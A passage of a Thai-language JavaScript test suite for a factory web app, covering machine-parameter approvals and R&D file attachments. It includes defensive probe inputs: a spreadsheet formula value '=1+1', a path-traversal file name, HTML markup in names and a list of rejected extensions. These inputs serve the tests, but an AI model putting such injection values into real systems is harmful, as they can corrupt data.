  approvals = { "C|2026-11-04|7": { result: "รับรองแล้ว" } };

  user = { name: "ช่างชล", role: "TECH" };
  assert.throws(() => run({ ids: ["A"] }), /เฉพาะหัวหน้างานหรือวิศวกร/);
  user = { name: "วิศวกรเอ", role: "ENG" };
  assert.throws(() => run({ ids: [] }), /ยังไม่ได้เลือกเครื่อง/);
  assert.throws(() => run({}), /ยังไม่ได้เลือกเครื่อง/);
  assert.throws(() => run({ ids: new Array(51).fill("A") }), /ไม่เกิน 50 เครื่อง/);
  assert.throws(() => run({ ids: ["A"], note: "ก".repeat(301) }), /ยาวเกิน 300/);
  assert.strictEqual(written.length, 0);

  const out = run({ ids: ["A", "B", "C", "D", "E", "ZZZ", "A"], note: "=1+1" });
  assert.strictEqual(written.length, 1, "เขียนครั้งเดียว");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(written[0].v.map((r) => [r[0], r[1], r[2], r[3], r[4], r[5]]))),
    [["A", "2026-11-04", "12", "รับรองแล้ว", "วิศวกรเอ", "'=1+1"], ["E", "2026-11-04", "7", "รับรองแล้ว", "วิศวกรเอ", "'=1+1"]], "รับรองเฉพาะ 'รอบล่าสุด' ที่ server หาเอง (A = 4 พ.ย. 12 น. ไม่ใช่รอบเก่า)");
  assert.strictEqual(out.bulk.approved, 2);
  assert.deepStrictEqual(out.bulk.skipped.map((s) => s.id + ":" + s.why).sort(), ["B:คุณเป็นคนลงบันทึกรอบนี้เอง", "C:รับรองแล้ว", "D:ยังไม่มีบันทึกของเครื่องนี้", "ZZZ:ไม่พบเครื่องในระบบพารามิเตอร์"].sort());
  assert.strictEqual(out.canApprove, true, "คืนสถานะการ์ดชุดใหม่ให้หน้าเว็บวาดต่อ");
  assert.ok(code.includes("canApprove: paramCanApprove_(viewer)"), "apiParamStatus บอกหน้าเว็บว่าคนนี้รับรองได้ไหม");
  // ทุกเครื่องถูกข้าม = ไม่เขียน
  written.length = 0;
  const none = run({ ids: ["B", "C"] });
  assert.deepStrictEqual([written.length, none.bulk.approved], [0, 0]);
}

{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8"), css = fs.readFileSync("gas/styles.html", "utf8");
  assert.ok(idx.includes('id="paramBulk"') && idx.includes('id="pcPickAll"') && idx.includes('id="pcBulkNote"') && idx.includes('id="pcBulkOk"') && idx.includes('id="pdHistN"') && idx.includes('id="pdHistTitle"'));
  assert.ok(/const pick = p\.canApprove && m\.date && !m\.approved && !\(m\.operator && m\.operator === ME\?\.name\);/.test(app), "การ์ดติ๊กได้เฉพาะ: คนรับรองได้ · มีรอบบันทึก · ยังไม่มีผล · ไม่ใช่รอบที่ตัวเองลง");
  assert.ok(app.includes('<div class="param-cell">') && /<\/button><\/div>`;\s*\}\)\.join\(""\)/.test(app) && /\.param-pick \{ position: absolute/.test(css), "ช่องติ๊กเป็นพี่น้องของปุ่มการ์ด (ปุ่มซ้อนช่องกรอกไม่ได้)");
  assert.ok(app.includes('$("#paramBulk").hidden = !$$("#paramCards .pc-pick").length;') && /\.pc-bulk\[hidden\] \{ display: none; \}/.test(css), "แถบรับรองโผล่เมื่อมีการ์ดที่ติ๊กได้");
  assert.ok(app.includes('gsAuth("apiParamMachine", id, pdHistN())') && app.includes('"apiParamMachine", paramOpen.id, pdHistN()'), "ตารางประวัติขอจำนวนรอบตามที่ผู้ใช้เลือก (รวมหลังรับรอง ที่ server คืน 7 รอบ)");

  const fn = (name, pre) => { const i = app.indexOf((pre || "") + "function " + name + "("), j = app.indexOf("\n}\n", i); return app.slice(i, j + 3); };
  // pdHistN: ค่าที่จำไว้ ต้องอยู่ในตัวเลือก ไม่งั้น 7
  const histN = (store) => new Function("localStorage", "PD_HIST_OPTS", app.slice(app.indexOf("const pdHistN = () => {"), app.indexOf("async function openParamMachine(")) + "; return pdHistN();")(
    { getItem: () => { if (store === "throw") throw new Error("blocked"); return store; } }, [7, 15, 30, 50]);
  assert.deepStrictEqual([histN("30"), histN("50"), histN("99"), histN("abc"), histN(null), histN("throw")], [30, 50, 7, 7, 7, 7], "เลือกได้ 7/15/30/50 · ค่าแปลก/เข้าที่เก็บไม่ได้ = 7");

  // pcBulkSync / pcBulkApprove
  const picks = [{ checked: true, dataset: { id: "EXT3-110" } }, { checked: true, dataset: { id: "UV 1" } }, { checked: false, dataset: { id: "Cut-Slot 2" } }];
  const els = { "#pcPickAll": { checked: false, indeterminate: false }, "#pcBulkCount": { textContent: "" }, "#pcBulkOk": { disabled: true }, "#pcBulkMsg": { className: "", textContent: "" }, "#pcBulkNote": { value: "ผ่านการตรวจ" } };
  const toasts = [], sent = [];
  PENDING.push((async () => {
    const sync = new Function("$", "$$", "tt", fn("pcBulkSync") + "; return pcBulkSync;")((s) => els[s], () => picks, (th) => th);
    sync();
    assert.deepStrictEqual([els["#pcBulkCount"].textContent, els["#pcBulkOk"].disabled, els["#pcPickAll"].indeterminate], ["เลือก 2 เครื่อง", false, true]);
    picks.forEach((p) => { p.checked = false; }); sync();
    assert.deepStrictEqual([els["#pcBulkOk"].disabled, els["#pcPickAll"].checked], [true, false]);
    picks.forEach((p) => { p.checked = true; }); sync();
    assert.deepStrictEqual([els["#pcPickAll"].checked, els["#pcBulkCount"].textContent], [true, "เลือก 3 เครื่อง"]);

    let stat = null, rendered = 0;
    const call = (reply) => new Function("$", "$$", "tt", "toast", "busyBtn", "gsAuth", "renderParamCards", "pcBulkSync", "setStat", fn("pcBulkApprove", "async ").replace("paramStat = d;", "setStat(d);") + "; return pcBulkApprove;")(
      (s) => els[s], () => picks, (th) => th, (m, ok) => toasts.push([m, ok]), () => () => {},
      async (n, p) => { sent.push({ n, p }); return reply; }, () => { rendered++; }, () => {}, (d) => { stat = d; });
    picks[2].checked = false;
    await call({ machines: [], bulk: { approved: 2, skipped: [] } })({});
    assert.deepStrictEqual([sent[0].n, sent[0].p.ids, sent[0].p.note], ["apiParamApproveLatest", ["EXT3-110", "UV 1"], "ผ่านการตรวจ"], "ส่งเฉพาะเครื่องที่ติ๊ก + หมายเหตุ (ส่งแต่รหัสเครื่อง ไม่ส่งวัน/รอบ)");
    assert.deepStrictEqual([els["#pcBulkNote"].value, rendered, stat && stat.bulk.approved, toasts[toasts.length - 1]], ["", 1, 2, ["รับรองแล้ว 2 เครื่อง", true]], "สำเร็จ: ล้างหมายเหตุ · วาดการ์ดใหม่ · ใช้สถานะชุดใหม่");
    await call({ machines: [], bulk: { approved: 1, skipped: [{ id: "UV 1", why: "คุณเป็นคนลงบันทึกรอบนี้เอง" }] } })({});
    assert.ok(/ข้าม 1 เครื่อง \(UV 1: /.test(toasts[toasts.length - 1][0]) && toasts[toasts.length - 1][1] === false, "มีเครื่องที่ถูกข้าม = บอกว่าเครื่องไหนเพราะอะไร");
    picks.forEach((p) => { p.checked = false; }); sent.length = 0;
    await call({})({});
    assert.strictEqual(sent.length, 0, "ไม่ได้ติ๊กอะไร = ไม่ยิง api");
  })());
}

// รับรองหลายรอบแล้ว server คืนตาราง 7 รอบ — ถ้าผู้ใช้เลือกดู 30 รอบ ต้องขอใหม่ตามจำนวนนั้น และไม่ทำผลรับรอง (bulk) หาย
{
  const app = fs.readFileSync("gas/app.html", "utf8");
  const i = app.indexOf("async function pdBulkApprove("), src = app.slice(i, app.indexOf("\n}\n", i) + 3);
  const els = { "#pdBulkMsg": { className: "", textContent: "" }, "#pdBulkNote": { value: "x" } };
  const picks = [{ checked: true, dataset: { date: "2026-11-04", round: "12" } }], calls = [], toasts = [];
  let opened = null, painted = null;
  PENDING.push((async () => {
    const f = new Function("$", "$$", "tt", "toast", "busyBtn", "gsAuth", "paintParamDetail", "pdBulkSync", "paramOpen", "pdHistN", "setOpen", src.replace("paramOpen = d;", "setOpen(d);") + "; return pdBulkApprove;")(
      (s) => els[s], () => picks, (th) => th, (m, ok) => toasts.push([m, ok]), () => () => {},
      async (n, id, p) => { calls.push([n, p]); return n === "apiParamApproveMany" ? { history: new Array(7), bulk: { approved: 1, skipped: [] } } : { history: new Array(30) }; },
      (d) => { painted = d; }, () => {}, { id: "EXT3-110" }, () => 30, (d) => { opened = d; });
    await f({});
    assert.deepStrictEqual(calls.map((c) => c[0]), ["apiParamApproveMany", "apiParamMachine"], "ขอตารางใหม่ตามจำนวนรอบที่ผู้ใช้เลือก");
    assert.strictEqual(calls[1][1], 30);
    assert.ok(painted.history.length === 30 && painted.bulk.approved === 1 && opened === painted, "ตารางเป็น 30 รอบ และข้อมูลผลรับรอง (bulk) ไม่หาย");
  })());
}

/* ═══ R&D: เอกสารแนบของโปรเจค (ไฟล์นำเสนอ/ผลทดสอบทดลอง) — ลากไฟล์มาวาง ═══ */
{
  const nodeCrypto = require("crypto");
  const g = {};
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  vm.runInNewContext(code, g);
  const heads = { [g.SHEET_RDPROJ]: g.RDPROJ_HEAD, [g.SHEET_RDTASK]: g.RDTASK_HEAD, [g.SHEET_RDLAB]: g.RDLAB_HEAD, [g.SHEET_RDLOG]: g.RDLOG_HEAD, [g.SHEET_RDFILE]: g.RDFILE_HEAD };
  const fk = {};
  const fake = (n) => fk[n] || (fk[n] = { rows: [], head: heads[n],
    getLastRow() { return this.rows.length + 1; },
    getRange(r, c, nr, nc) { const me = this; return { setNumberFormat() {}, getValues: () => me.rows.slice(r - 2, r - 2 + nr).map((x) => x.slice()), setValues: (v) => { v.forEach((x, i) => { me.rows[r - 2 + i] = x.slice(); }); } }; },
    appendRow(x) { this.rows.push(x.slice()); } });
  const objs = (n) => (fk[n] ? fk[n].rows.map((r) => Object.fromEntries(fk[n].head.map((h, i) => [h, r[i]]))) : []);
  let user = { name: "นักวิจัย", email: "r@x", role: "TECH", perms: "RD" };
  Object.assign(g, { requireAuth_: () => Object.assign({}, user), partSheet_: () => "", sheet_: (n) => fake(n), partsRead_: (n) => objs(n), writeAudit_: () => {},
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }, SpreadsheetApp: { flush() {} },
    CacheService: { getScriptCache: () => ({ get: () => null, put() {}, remove() {} }) }, rdToday_: () => "2026-11-04", Logger: { log() {} } });
  const signed = (buf) => Array.from(buf, (b) => (b > 127 ? b - 256 : b));
  g.Utilities = { DigestAlgorithm: { SHA_256: "sha256" },
    base64Decode: (s) => { if (/[^A-Za-z0-9+\/=]/.test(s)) throw new Error("bad base64"); return signed(Buffer.from(s, "base64")); },
    base64Encode: (bytes) => Buffer.from(bytes.map((b) => b & 255)).toString("base64"),
    computeDigest: (alg, bytes) => signed(nodeCrypto.createHash("sha256").update(Buffer.from(bytes.map((b) => b & 255))).digest()),
    newBlob: (bytes, mime, name) => ({ getBytes: () => bytes, mime, name }), formatDate: (d) => d.toISOString().slice(0, 10) };
  const store = {}, props = {}, created = [];
  const folder = { getId: () => "FOLDER1", isTrashed: () => false, createFile: (blob) => { const id = "FILE" + (created.length + 1); store[id] = blob; created.push(blob); return { getId: () => id }; } };
  g.DriveApp = { getFolderById: () => folder, createFolder: () => folder, getFileById: (id) => { if (!store[id]) throw new Error("no file"); return { getBlob: () => ({ getBytes: () => store[id].getBytes() }) }; } };
  g.PropertiesService = { getScriptProperties: () => ({ getProperty: (k) => props[k] || null, setProperty: (k, v) => { props[k] = v; } }) };
  const J = (o) => JSON.parse(JSON.stringify(o));

  // โปรเจคตั้งต้น 2 โปรเจค
  const P = (id, st) => { const r = g.RDPROJ_HEAD.map(() => ""); r[0] = id; r[1] = "โปรเจค " + id; r[g.RDPROJ_HEAD.indexOf("สถานะ")] = st; return r; };
  fake(g.SHEET_RDPROJ).rows.push(P("RD-P-2610-001", "กำลังทำ"), P("RD-P-2610-002", "เสร็จ"));
  const B = (...parts) => Buffer.concat(parts.map((p) => (Buffer.isBuffer(p) ? p : Buffer.from(p))));
  const ZIP = (x) => B(Buffer.from([0x50, 0x4B, 0x03, 0x04]), x || "deck"), OLE = (x) => B(Buffer.from([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]), x || "old");
  const PNG = B(Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]), "img"), JPG = B(Buffer.from([0xFF, 0xD8, 0xFF, 0xE0]), "img"), PDF = (x) => B("%PDF-1.4\n", x || "ผล", "\n%%EOF");
  const A = (o) => J(g.apiRdAttach("t", Object.assign({ project: "RD-P-2610-001", kind: "นำเสนอ", note: "" }, o)));
  const att = (name, buf, extra) => A(Object.assign({ name, b64: buf.toString("base64") }, extra));

  // สิทธิ์: ดูอย่างเดียว/ไม่มีสิทธิ์ R&D/DCC แนบไม่ได้
  user = { name: "ผู้บริหาร", email: "b@x", role: "ENG", perms: "RDVIEW" };
  assert.throws(() => att("a.pptx", ZIP()), /ดูข้อมูล R&D ได้อย่างเดียว/);
  user = { name: "ช่าง", email: "t@x", role: "TECH", perms: "" };
  assert.throws(() => att("a.pptx", ZIP()), /ไม่มีสิทธิ์ใช้งาน R&D/);
  user = { name: "ดีซีซี", email: "d@x", role: "MT", perms: "DCC" };
  assert.throws(() => att("a.pptx", ZIP()), /ไม่มีสิทธิ์ใช้งาน R&D|ดูข้อมูลได้อย่างเดียว/, "DCC แนบไม่ได้ (ฉากนี้จำลอง requireAuth_ จึงถูกกันที่ rdLevel_; ตัวจริงถูกกันที่ requireAuth_ ก่อน)");
  user = { name: "นักวิจัย", email: "r@x", role: "TECH", perms: "RD" };

  // ตรวจอินพุต: โปรเจค/ประเภท/ชนิดไฟล์/เนื้อไฟล์/ขนาด/ข้อมูลเสีย
  assert.throws(() => att("a.pptx", ZIP(), { project: "RD-P-9999-999" }), /ไม่พบโปรเจค/);
  assert.throws(() => att("a.pptx", ZIP(), { project: "" }), /ต้องระบุ/);
  assert.throws(() => att("a.pptx", ZIP(), { kind: "ลับสุดยอด" }), /ประเภทเอกสาร/);
  ["virus.exe", "bundle.zip", "noext", "page.html", "macro.xlsm", "x.js", "readme.txt"].forEach((n) => assert.throws(() => att(n, ZIP()), /รับเฉพาะไฟล์/, n + " ต้องถูกปฏิเสธ"));
  assert.throws(() => att("deck.pptx", PDF()), /เนื้อไฟล์ไม่ตรงกับนามสกุล \.pptx/, "เปลี่ยนนามสกุลมาหลอก");
  assert.throws(() => att("x.pdf", ZIP()), /เนื้อไฟล์ไม่ตรง/);
  assert.throws(() => att("x.png", JPG), /เนื้อไฟล์ไม่ตรง/);
  assert.throws(() => att("old.ppt", ZIP()), /เนื้อไฟล์ไม่ตรง/, "ppt เก่าต้องเป็น OLE ไม่ใช่ zip");
  assert.throws(() => att("data.csv", B("a,b\n1,\u0000\u0000")), /เนื้อไฟล์ไม่ตรง/, "CSV ที่มีไบต์ 0 = ไม่ใช่ข้อความ");
  assert.throws(() => A({ name: "e.pptx", b64: "" }), /ไม่พบข้อมูลไฟล์/);
  assert.throws(() => A({ name: "e.pptx", b64: "###" }), /เสียหาย/);
  assert.throws(() => att("big.pptx", B(Buffer.from([0x50, 0x4B, 0x03, 0x04]), Buffer.alloc(8 * 1024 * 1024))), /ไฟล์ใหญ่เกิน 8 MB/);
  assert.throws(() => att("a.pptx", ZIP(), { note: "ก".repeat(201) }), /ยาวเกิน 200/);
  assert.strictEqual(created.length, 0, "ปฏิเสธทุกกรณีแล้วต้องไม่มีไฟล์เข้า Drive");
  assert.strictEqual(objs(g.SHEET_RDFILE).length, 0, "และไม่มีแถวในทะเบียน");

  // ชนิดที่รับครบ: เนื้อไฟล์ตรง → แนบได้ · ชื่อถูกล้างพาธ · เก็บแฮช/ขนาด/ประเภท/หมายเหตุ/โปรเจค · ไม่เปิดเผยรหัสไฟล์ Drive
  const first = att("C:\\fakepath\\..\\สรุปผลทดสอบ Recycle 60%.pptx", ZIP("สไลด์1"), { note: "  สรุปผลรอบ 2  ", kind: "นำเสนอ" });
  assert.strictEqual(first["ชื่อไฟล์"], "สรุปผลทดสอบ Recycle 60%.pptx", "ตัดพาธฝั่งเครื่องผู้ใช้ทิ้ง");
  assert.deepStrictEqual([first["รหัสไฟล์"], first["รหัสโปรเจค"], first["ประเภทเอกสาร"], first["หมายเหตุ"], first["สถานะ"], first["รหัสตัวอย่าง"]], ["RD-F-2611-001", "RD-P-2610-001", "นำเสนอ", "สรุปผลรอบ 2", "ปกติ", ""]);
  assert.strictEqual(first["SHA-256"], nodeCrypto.createHash("sha256").update(ZIP("สไลด์1")).digest("hex"));
  assert.ok(!("Drive ไฟล์" in first) && !JSON.stringify(g.apiRdBoard("t").files).includes("FILE1"), "ไม่ส่งรหัสไฟล์ใน Drive ออกหน้าเว็บ");
  assert.strictEqual(created[0].name, "RD-P-2610-001_สรุปผลทดสอบ Recycle 60%.pptx", "ชื่อใน Drive นำหน้าด้วยรหัสโปรเจค");
  assert.strictEqual(created[0].mime, "application/vnd.openxmlformats-officedocument.presentationml.presentation");
  [["ผล.xlsx", ZIP("x"), "ผลทดสอบ/ทดลอง"], ["รายงาน.docx", ZIP("d"), "รายงาน"], ["เก่า.ppt", OLE(), "นำเสนอ"], ["เก่า.xls", OLE("x"), "ข้อมูลดิบ/ตารางผล"], ["เก่า.doc", OLE("d"), "รายงาน"],
   ["ภาพ.png", PNG, "รูปภาพ"], ["ภาพ.JPG", JPG, "รูปภาพ"], ["ภาพ2.jpeg", B(JPG, "2"), "รูปภาพ"], ["ตาราง.csv", B("วัน,ค่า\n1,2\n"), "ข้อมูลดิบ/ตารางผล"], ["ผล.pdf", PDF(), "ผลทดสอบ/ทดลอง"]]
    .forEach(([n, buf, k]) => assert.strictEqual(att(n, buf, { kind: k })["ประเภทเอกสาร"], k, n + " แนบได้"));
  assert.strictEqual(objs(g.SHEET_RDFILE).length, 11);

  // ซ้ำ: ไฟล์เดียวกันในโปรเจคเดียวกันแนบซ้ำไม่ได้ · ต่างโปรเจคได้ · ยกเลิกแล้วแนบใหม่ได้
  assert.throws(() => att("copy of deck.pptx", ZIP("สไลด์1")), /แนบกับโปรเจค RD-P-2610-001 ไว้แล้ว/);
  assert.strictEqual(att("deck.pptx", ZIP("สไลด์1"), { project: "RD-P-2610-002" })["รหัสโปรเจค"], "RD-P-2610-002");
  g.apiRdVoidFile("t", first["รหัสไฟล์"], "แนบผิด");
  assert.strictEqual(att("deck2.pptx", ZIP("สไลด์1"))["รหัสไฟล์"], "RD-F-2611-013", "ยกเลิกไฟล์เดิมแล้ว แนบไฟล์เดียวกันใหม่ได้");

  // เปิดไฟล์: ส่งชนิดไฟล์กลับ ให้หน้าเว็บตั้ง mime ถูก (ไม่ใช่ PDF ทุกไฟล์)
  const got = J(g.apiRdGetFile("t", "RD-F-2611-002"));
  assert.deepStrictEqual([got.name, got.mime], ["ผล.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"]);
  assert.strictEqual(J(g.apiRdGetFile("t", "RD-F-2611-011")).mime, "application/pdf");
  assert.ok(Buffer.from(got.b64, "base64").equals(ZIP("x")), "เนื้อไฟล์ที่เปิดตรงกับที่แนบ");

  // ไฟล์ PDF ผล Lab เดิม: เติมโปรเจค/ประเภทให้ด้วย จึงโผล่ในรายการเอกสารของโปรเจค · บอร์ดส่งรายการชนิดไฟล์/ประเภทให้หน้าเว็บ
  const lab = J(g.apiRdSaveLab("t", { project: "RD-P-2610-001", tests: "ทดสอบดึง", lab: "Lab", kind: "ภายนอก" }))["รหัสตัวอย่าง"];
  const lf = J(g.apiRdUploadFile("t", { lab, name: "lab.pdf", b64: PDF("lab").toString("base64") }));
  assert.deepStrictEqual([lf["รหัสตัวอย่าง"], lf["รหัสโปรเจค"], lf["ประเภทเอกสาร"]], [lab, "RD-P-2610-001", "ผลทดสอบ/ทดลอง"]);
  const board = J(g.apiRdBoard("t"));
  assert.deepStrictEqual(board.opts.dockinds, ["นำเสนอ", "ผลทดสอบ/ทดลอง", "รายงาน", "ข้อมูลดิบ/ตารางผล", "รูปภาพ", "อื่น ๆ"]);
  assert.ok(["pptx", "xlsx", "pdf", "csv", "png", "jpg"].every((e) => board.opts.docext.includes(e)) && !board.opts.docext.some((e) => ["exe", "zip", "html", "js", "xlsm"].includes(e)), "ไม่มีชนิดอันตรายในรายการที่รับ");
  // TV ไม่เห็นเอกสาร
  user = { name: "ทีวี", email: "tv@x", role: "TV", perms: "" };
  assert.deepStrictEqual(J(g.apiRdBoard("t")).files, [], "จอ TV ไม่เห็นรายการไฟล์");
}

// ── ฝั่งหน้าเว็บ: แท็บ "เอกสารแนบ" + ลากวาง ──
{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8"), css = fs.readFileSync("gas/styles.html", "utf8");
  assert.ok(/data-rdsub="docs"[^>]*>เอกสารแนบ</.test(idx), "มีแท็บ เอกสารแนบ ใน R&D");
  assert.ok(app.includes('RD.sub === "docs" ? rdDocsHtml()') && /\.rd-drop\.over/.test(css) && /\.rd-drop:focus-within/.test(css), "แท็บวาดหน้าเอกสาร + สไตล์พื้นที่วาง (โฟกัสด้วยคีย์บอร์ดได้)");
  assert.ok(/<label id="rdDrop" class="rd-drop" for="rdDocInput">/.test(app) && /<input id="rdDocInput" class="sr-only" type="file" multiple/.test(app), "พื้นที่วางเป็น label ของ input file หลายไฟล์ — กดเลือกไฟล์ได้ด้วย");
  assert.ok(/body\?\.addEventListener\("drop", \(e\) => \{ const z = e\.target\.closest\("#rdDrop"\); if \(!z\) return; e\.preventDefault\(\);/.test(app), "ปล่อยไฟล์บนพื้นที่วาง = ไม่ให้เบราว์เซอร์เปิดไฟล์เอง");
  assert.ok(/\["dragover", "drop"\]\.forEach\(\(ev\) => window\.addEventListener\(ev,/.test(app) && app.includes('RD.sub === "docs" && e.dataTransfer'), "ปล่อยพลาดนอกพื้นที่ในหน้านี้ก็ไม่ออกจากระบบไปหน้าไฟล์");
  assert.ok(app.includes('type: r.mime || "application/pdf"'), "เปิด/ดาวน์โหลดตามชนิดไฟล์จริง");

  const fn = (name, pre) => { const i = app.indexOf((pre || "") + "function " + name + "("), j = app.indexOf("\n}\n", i); return app.slice(i, j + 3); };
  const esc = (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
  const D = { opts: { dockinds: ["นำเสนอ", "ผลทดสอบ/ทดลอง"], docext: ["pdf", "pptx", "csv"] }, projects: [{ "รหัสโปรเจค": "P1", "ชื่อโปรเจค": "Recycle <b>60%</b>", "สถานะ": "เสร็จ" }, { "รหัสโปรเจค": "P2", "ชื่อโปรเจค": "UPVC", "สถานะ": "กำลังทำ" }],
    labs: [{ "รหัสตัวอย่าง": "L1", "รหัสโปรเจค": "P2" }],
    files: [{ "รหัสไฟล์": "F1", "ชื่อไฟล์": "สไลด์ <i>1</i>.pptx", "สถานะ": "ปกติ", "รหัสโปรเจค": "P2", "ประเภทเอกสาร": "นำเสนอ", "ขนาด (KB)": 2048, "อัปโหลดโดย": "นักวิจัย", "อัปโหลดเมื่อ": "2026-11-04T01:00:00Z", "หมายเหตุ": "สรุป", "รหัสตัวอย่าง": "" },
      { "รหัสไฟล์": "F2", "ชื่อไฟล์": "lab.pdf", "สถานะ": "ปกติ", "รหัสโปรเจค": "", "รหัสตัวอย่าง": "L1", "ขนาด (KB)": 12, "อัปโหลดโดย": "ก", "อัปโหลดเมื่อ": "2026-11-03T01:00:00Z" },
      { "รหัสไฟล์": "F3", "ชื่อไฟล์": "เก่า.pdf", "สถานะ": "ยกเลิก", "เหตุผลยกเลิก": "แนบผิด", "รหัสโปรเจค": "P2", "ขนาด (KB)": 5, "อัปโหลดโดย": "ข", "อัปโหลดเมื่อ": "2026-11-02T01:00:00Z" }] };
  const render = (level, st) => {
    const RDx = Object.assign({ data: D, docProj: "", docKind: "", docFilter: "", docVoid: false, docQ: [] }, st);
    return new Function("RD", "tt", "esc", "rdEdit", "rdFileProject", "rdDocQHtml", fn("rdDocsHtml") + "; return rdDocsHtml();")(
      RDx, (th) => th, esc, () => level === "edit", (f) => f["รหัสโปรเจค"] || ((D.labs.find((l) => l["รหัสตัวอย่าง"] === f["รหัสตัวอย่าง"]) || {})["รหัสโปรเจค"] || ""), () => "");
  };
  const ed = render("edit");
  assert.ok(ed.includes('id="rdDrop"') && ed.includes("rdDocProj") && ed.includes('accept=".pdf,.pptx,.csv"'), "แก้ได้: มีพื้นที่วาง + เลือกโปรเจค + จำกัดชนิดไฟล์ตามที่ server ส่ง");
  assert.ok(ed.includes("สไลด์ &lt;i&gt;1&lt;/i&gt;.pptx") && !ed.includes("<i>1</i>") && ed.includes("Recycle &lt;b&gt;60%&lt;/b&gt;") && !ed.includes("<b>60%</b>"), "ชื่อไฟล์/โปรเจคที่ผู้ใช้ตั้งถูก escape");
  assert.ok(ed.includes("lab.pdf") && ed.includes("P2 · UPVC") && ed.includes("ตัวอย่าง Lab L1"), "ไฟล์ผล Lab เดิมขึ้นรวมในโปรเจคของตัวอย่าง");
  assert.ok(!ed.includes("เก่า.pdf") && ed.includes("2.0 MB"), "ซ่อนไฟล์ที่ยกเลิก · ขนาดเกิน 1 MB แสดงเป็น MB");
  assert.ok(ed.includes("P1") && /ยังไม่มีไฟล์แนบ: <b>P1<\/b>/.test(ed), "โปรเจคที่ปิดเป็นเสร็จแต่ไม่มีไฟล์ = เตือน (ไม่บล็อก)");
  assert.ok(ed.includes('data-rddocvoid="F1"') && ed.includes("rdDocWhy"), "แก้ได้: ปุ่มยกเลิกไฟล์ + ช่องเหตุผล");
  const v = render("view");
  assert.ok(!v.includes("rdDrop") && !v.includes("data-rddocvoid") && !v.includes("rdDocWhy") && v.includes("data-rdfile=\"F1\""), "ดูอย่างเดียว: เปิดไฟล์ได้ ไม่มีพื้นที่วาง/ปุ่มยกเลิก");
  const filt = render("edit", { docFilter: "P2", docVoid: true });
  assert.ok(filt.includes("เก่า.pdf") && filt.includes("แนบผิด") && !render("edit", { docFilter: "P1" }).includes("สไลด์"), "ตัวกรองโปรเจค + แสดงไฟล์ที่ยกเลิก (พร้อมเหตุผล)");

  // อัปโหลด: ทีละไฟล์ตามลำดับ · ข้ามไฟล์ที่ไม่ผ่านโดยไม่หยุดทั้งชุด · ต้องเลือกโปรเจคก่อน · คัดลอกรายการไฟล์ก่อนช่องถูกรีเซ็ต
  const toasts = [], calls = [], els = { "#rdDocProj": { value: "P2" }, "#rdDocKind": { value: "นำเสนอ" }, "#rdDocNote": { value: " หมายเหตุ " } };
  const RDu = { data: D, docQ: [], sub: "docs" };
  const mk = (gs) => new Function("RD", "$", "tt", "toast", "gsAuth", "rdExtOf", "rdReadB64", "rdPaintDocQ", "rdLoad", "paintRd", "RD_FILE_MAX", "rdLoadCalls", fn("rdDocUpload", "async ") + "; return rdDocUpload;")(
    RDu, (s) => els[s], (th) => th, (m, ok) => toasts.push([m, ok]), gs, (n) => ((/\.([A-Za-z0-9]{2,5})$/.exec(n) || [])[1] || "").toLowerCase(), async (f) => "B64:" + f.name, () => {}, async () => { calls.push("load"); }, () => { calls.push("paint"); }, 8 * 1024 * 1024, null);
  PENDING.push((async () => {
    const order = [];
    const up = mk(async (n, p) => { order.push(p.name); if (p.name === "boom.pptx") throw new Error("ไฟล์นี้แนบกับโปรเจค P2 ไว้แล้ว"); return { "รหัสไฟล์": "RD-F-" + p.name }; });
    const list = [{ name: "a.pptx", size: 100 }, { name: "virus.exe", size: 10 }, { name: "huge.pdf", size: 9 * 1024 * 1024 }, { name: "boom.pptx", size: 5 }, { name: "ok.csv", size: 3 }];
    const p = up(list); list.length = 0;                                           // ผู้เรียกล้างรายการทันที (เหมือน input.value = "") — ต้องไม่กระทบ
    await p;
    assert.deepStrictEqual(order, ["a.pptx", "boom.pptx", "ok.csv"], "ส่งทีละไฟล์ตามลำดับ · ข้ามไฟล์ชนิดไม่รับ/ใหญ่เกิน · ไม่ยิงถึง server");
    assert.deepStrictEqual(RDu.docQ.map((q) => q.state), ["ok", "err", "err", "err", "ok"]);
    assert.ok(/ชนิดไฟล์ \.exe ไม่รองรับ/.test(RDu.docQ[1].msg) && /เกิน 8 MB/.test(RDu.docQ[2].msg) && /แนบกับโปรเจค P2 ไว้แล้ว/.test(RDu.docQ[3].msg), "แต่ละไฟล์บอกเหตุที่ไม่ผ่าน");
    assert.deepStrictEqual([toasts[toasts.length - 1], calls], [["แนบแล้ว 2 จาก 5 ไฟล์", false], ["load", "paint"]], "สรุปจำนวน · โหลดตารางใหม่แล้ววาดซ้ำ");
    assert.deepStrictEqual([RDu.docProj, RDu.docKind], ["P2", "นำเสนอ"], "จำโปรเจค/ประเภทที่เลือกไว้ ลากชุดต่อไปไม่ต้องเลือกใหม่");
    // ไม่ได้เลือกโปรเจค = ไม่ส่งอะไรเลย
    els["#rdDocProj"].value = ""; order.length = 0;
    await mk(async () => { order.push("x"); return {}; })([{ name: "a.pptx", size: 1 }]);
    assert.deepStrictEqual([order.length, toasts[toasts.length - 1][1]], [0, false], "ต้องเลือกโปรเจคก่อน");
  })());
}

// เครื่องมืออ่านไฟล์ .glb สำหรับทำผังโรงงานจากโมเดล SketchUp — คำนวณกล่องขอบเขตในพิกัดโลก (เลื่อน/หมุน/สเกลซ้อนกัน) + นับสามเหลี่ยม
{
  const r = require("child_process").spawnSync(process.execPath, ["tools/glb_inspect.js", "--selftest"], { encoding: "utf8" });
  assert.strictEqual(r.status, 0, "tools/glb_inspect.js --selftest ต้องผ่าน: " + r.stderr + r.stdout);
  assert.ok(/selftest OK/.test(r.stdout));
}

// เครื่องมืออ่านไฟล์ .obj ของ SketchUp — หน่วยนิ้ว→เมตร, แกน Y ขึ้น→Z สูง, ตัดคำนำ MeshN/คำท้าย Model ออกจากชื่อกลุ่ม
{
